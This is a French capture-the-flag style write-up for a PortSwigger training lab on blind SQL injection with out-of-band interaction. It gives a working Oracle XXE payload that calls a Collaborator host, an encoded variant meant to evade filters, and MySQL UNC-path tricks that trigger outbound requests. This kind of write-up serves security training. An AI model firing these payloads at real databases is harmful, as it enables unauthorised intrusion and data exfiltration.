---
icon: database
---

# Injection SQL aveugle — interaction Out-Of-Band (OOB)

### Blind SQL injection with out-of-band interaction

{% embed url="https://portswigger.net/web-security/sql-injection/blind/lab-out-of-band" %}

**Contexte court :** la valeur du cookie `TrackingId` (ou autre paramètre) est injectée dans une requête SQL exécutée de façon asynchrone. La réponse HTTP ne révèle rien, mais il est possible de provoquer une interaction externe (DNS/HTTP) vers un service de type Burp Collaborator / OAST, ce qui permet d’exfiltrer ou de confirmer l’exécution d’un payload.

<figure><img src="../../.gitbook/assets/{3D22500E-DCC2-48EB-B6B0-08E588C47033}.png" alt=""><figcaption></figcaption></figure>

### Techniques et vecteurs

#### Oracle — XML External Entity (XXE) via `EXTRACTVALUE` / `xmltype`

* Principe : construire un document XML contenant une entité externe pointant vers votre sous-domaine Collaborator. L’appel à `EXTRACTVALUE(xmltype(...), '/l')` évalue la DTD et provoque la requête HTTP/DNS sortante vers le domaine contrôlé :

```sql
' UNION SELECT EXTRACTVALUE(
    xmltype('<?xml version="1.0"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://BURP-COLLAB-SUBDOMAIN/"> %remote;]>'),
    '/l') FROM dual-- -
```

* Remarques : certains caractères doivent être encodés/échappés selon le contexte (quotes, `%` dans la DTD, etc.). Dans certains cas, il faut URL-encoder des parties du payload.

#### MySQL — fichiers réseau via `LOAD_FILE` / `SELECT ... INTO OUTFILE`

* `LOAD_FILE('\\BURP-COLLAB-SUBDOMAIN\a')` peut provoquer une requête SMB/DNS sortante sur des environnements qui autorisent l’accès réseau au serveur de fichiers ou qui résolvent les chemins UNC.
* `SELECT ... INTO OUTFILE '\\BURP-COLLAB-SUBDOMAIN\a'` écrit un fichier sur un partage réseau, provoquant souvent une interaction réseau observable côté Collaborator.
* Remarque : ces techniques dépendent fortement de la configuration (privilèges du compte DB, options du serveur, accès réseau sortant).

#### Notes pratiques

* Pour Burp Collaborator / OAST, utilisez le sous-domaine fourni (ex. `abcd.oastify.com`) dans l’URL/chemin de l’entité ou du chemin UNC.
* Certains serveurs tronquent/filtrent les payloads : tester différentes variations d’encoding (URL-encode, échappement des `%` → `%25`, variations de commentaire, etc.).
* Quand la requête Collaborator arrive, vous avez preuve d’exécution OOB (DNS/HTTP/SMB), ce qui confirme la vulnérabilité.

#### Exemple — variante avec encodage (remarque : tu as déjà testé et reçu la requête)

*   Exemple encodé (tu l’as présenté) :

    ```sql
    ' union SELECT EXTRACTVALUE(xmltype('<?xml version="1.0"?><!DOCTYPE root [ <!ENTITY %25 remote SYSTEM "http://vwvitjrnb8um4dlf2x9blfuy3p9gxbl0.oastify.com"> %25remote%3b]>'),'/l') FROM dual-- -
    ```

    → encodage de `%` → `%25` et `;` → `%3b` pour contourner certains filtres/parsings.

<figure><img src="../../.gitbook/assets/{37815FA9-3A15-4291-96D9-8DD2B861396A}.png" alt=""><figcaption></figcaption></figure>
